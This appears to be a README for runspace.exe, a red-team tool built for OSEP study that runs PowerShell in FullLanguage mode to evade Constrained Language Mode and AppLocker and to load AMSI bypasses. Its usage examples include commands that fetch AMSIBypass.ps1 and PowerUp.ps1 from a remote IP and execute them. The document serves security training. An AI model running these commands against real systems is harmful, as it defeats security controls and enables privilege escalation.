# Runspace.exe — Advanced PowerShell Runspace Console
<img width="724" height="704" alt="image" src="https://github.com/user-attachments/assets/356f5ac1-2052-4b0b-9c6c-22e8bf102d81" />

## Overview

`runspace.exe` is a custom .NET Framework 4.8 console application that creates and manages a **PowerShell runspace** outside of the standard `powershell.exe`. This tool was developed as part of OSEP course study to explore and demonstrate **Constrained Language Mode (CLM) bypasses** using runspaces.

By leveraging the `System.Management.Automation` assemblies directly, the tool executes PowerShell code in **FullLanguage** mode regardless of AppLocker or Device Guard policies that normally restrict `powershell.exe`.

Key features include:

* Full interactive REPL with history and tab completion
* Sequential script execution (`-script`, `-file`, `-url`)
* Support for AMSI bypasses (loaded first, affect subsequent scripts)
* Function calls after loading (`-call`)
* Output redirection to stdout or file
* Optional enforcement of FullLanguage (`-require-full`)
* Interactive prompts supported via custom `PSHost` (e.g., `Read-Host`, `Get-Credential`)
* Banner and help system

---

## Building the Project

### Requirements

* Visual Studio 2019 or newer
* Target Framework: **.NET Framework 4.8**
* Project type: **Console Application**

### Adding References

The default Visual Studio environment will not automatically resolve `System.Management.Automation`.

1. In **Solution Explorer**, right-click **References** → **Add Reference...**
2. Select the **Browse...** button at the bottom.
3. Navigate to:

   ```
   C:\Windows\assembly\GAC_MSIL\System.Management.Automation\1.0.0.0__31bf3856ad364e35
   ```
4. Choose `System.Management.Automation.dll` and add it.

Once added, the namespaces `System.Management.Automation` and `System.Management.Automation.Runspaces` will resolve.

---

## Usage
<img width="624" height="529" alt="image" src="https://github.com/user-attachments/assets/df71e76c-3e7b-4415-87c8-c5dcb4a6578f" />

```text
Usage: runspace.exe [options]

Options (order matters; flags may repeat):
  -script "<code>"     Add inline PowerShell code
  -file   <path>       Add a local .ps1 script file
  -url    <url>        Add a script fetched from URL
  -call   <func>       Call function after all loads
  -out    <path>       Write output to file (default: stdout)
  -i                   Interactive REPL after loads
  -require-full        Exit early if LanguageMode != FullLanguage
  -no-banner           Suppress banner in interactive mode

Examples:
  runspace.exe -i
  runspace.exe -script "Get-Date" -i
  runspace.exe -file C:\temp\AMSIBypass.ps1 -i
  runspace.exe -url https://example.com/script.ps1 -call Invoke-AllChecks -i
  runspace.exe -file C:\tools\PowerUp.ps1 -call Invoke-AllChecks -out results.txt
  runspace.exe -script "Import-Module .\MyModule.psm1" -i
```

---

## Interactive Features

* **Tab completion**: works for commands, paths, and parameters
* **History**: use Up/Down arrows
* **Ctrl+C**: cancel current input line
* **Ctrl+D / `exit`**: quit the REPL
* **Prompts**: `Read-Host`, `Get-Credential`, and `$host.UI` work as expected

---

## Example: Constrained Language Mode Bypass

On a Windows 10 host with CLM enforced:

```powershell
PS C:\> $ExecutionContext.SessionState.LanguageMode
ConstrainedLanguage

PS C:\> runspace.exe -url http://192.168.45.238/AMSIBypass.ps1 -url http://192.168.45.238/PowerUp.ps1 -call Invoke-AllChecks -i

Language Mode: FullLanguage
Scripts loaded. Entering interactive mode...

C:\Windows\Temp [FullLanguage] PS> $ExecutionContext.SessionState.LanguageMode
FullLanguage
```

The runspace executes in **FullLanguage** and loaded scripts (e.g., PowerUp.ps1) execute unrestricted.

---

## Notes

* AMSI bypasses must be loaded **before** other scripts to affect them.
* Use `-require-full` if you want the program to exit early when CLM is still enforced.

---

## Disclaimer

This project was created **for educational purposes** in the context of authorised red-team and penetration testing activities (OSEP). Do not use outside of controlled lab environments or without explicit permission.
